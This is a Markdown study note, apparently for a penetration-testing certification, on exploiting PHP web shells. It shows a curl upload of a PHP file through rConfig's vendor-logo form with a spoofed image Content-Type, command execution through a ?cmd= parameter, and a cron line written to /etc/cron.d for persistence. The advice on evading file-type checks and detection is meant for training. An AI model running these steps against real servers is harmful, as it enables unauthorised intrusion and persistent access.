```markdown
---
tags:
  - cpts
  - penetration-testing
  - php-web-shells
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# PHP Web Shells

> **🎯 Objective:** Understand how to exploit PHP web shells and their implications in a penetration testing context.

---

## 📋 Overview

PHP (Hypertext Preprocessor) is an open-source general-purpose scripting language typically used as part of a web stack that powers websites. As of October 2021, PHP is the most popular server-side programming language, used by 78.6% of all websites whose server-side programming language is known (W3Techs survey).

## Why PHP Web Shells Matter

Since PHP processes code and commands on the server-side, we can use pre-written payloads to:
- Gain a shell through the browser
- Initiate a reverse shell session with our attack box
- Execute commands on the underlying operating system

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -p80,443 target.com
```

### Service-Specific Enumeration
```bash
curl -s http://target.com | grep phpinfo
curl -s http://target.com/admin | grep login
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| File upload vulnerabilities in PHP-based applications | Allows uploading malicious files | High |
| Default credentials for web applications | Easy access to administrative interfaces | Medium |

### Misconfiguration Checklist
- [ ] Unrestricted file uploads
- [ ] Weak or default passwords
- [ ] Missing security headers

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: rConfig Vendor Logo Upload
```bash
# Step-by-step process using Burp Suite and PHP web shell payload
curl -X POST -F "logo=@connect.php" http://target.com/devices/vendors/add
```

#### Example POST Request Structure:
```http
POST /devices/vendors/add HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

------WebKitFormBoundary...
Content-Disposition: form-data; name="logo"; filename="connect.php"
Content-Type: image/gif

<?php
// PHP web shell code here
?>
------WebKitFormBoundary...
```

### Attack Vector 2: Command Execution via Web Shell
```bash
# Example command execution using a simple PHP web shell
http://target.com/connect.php?cmd=id
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use the uploaded PHP web shell to escalate privileges
curl -s http://target.com/connect.php?cmd=whoami
```

### Persistence & Lateral Movement
```bash
# Example of establishing persistence using a cron job
echo "* * * * * /usr/bin/php /var/www/html/connect.php" > /etc/cron.d/persistent_shell
```

---

## 🗺️ Exam Mental Model

```text
PHP Web Shells -> File Upload Vulnerabilities -> Exploitation (Burp Suite, PHP Payload) -> Command Execution -> Privilege Escalation -> Persistence
```

> [!SUCCESS] PHP Web Shell Rule of Thumb
> Always ensure the Content-Type is set to a non-PHP type when uploading malicious files.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| File upload vulnerabilities | Monitor web server logs for unusual file uploads | Implement strict file type validation and whitelist approach |
| Default credentials | Use account lockout policies and multi-factor authentication | Regularly update default passwords |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. PHP web shells allow executing commands on the server.
> 2. Bypassing file type restrictions is crucial for successful exploitation.
> 3. Proper cleanup and stealth are essential to avoid detection.

---

## 🔗 Related Topics

- [[php-vulnerabilities]]
- [[web-application-security]]
- [[file-upload-exploits]]

---

## 🧪 Practice

- [ ] HTB Room: rConfig
- [ ] CTF Challenge: Web Shell Upload
- [ ] Reproduce exploit manually without tools
```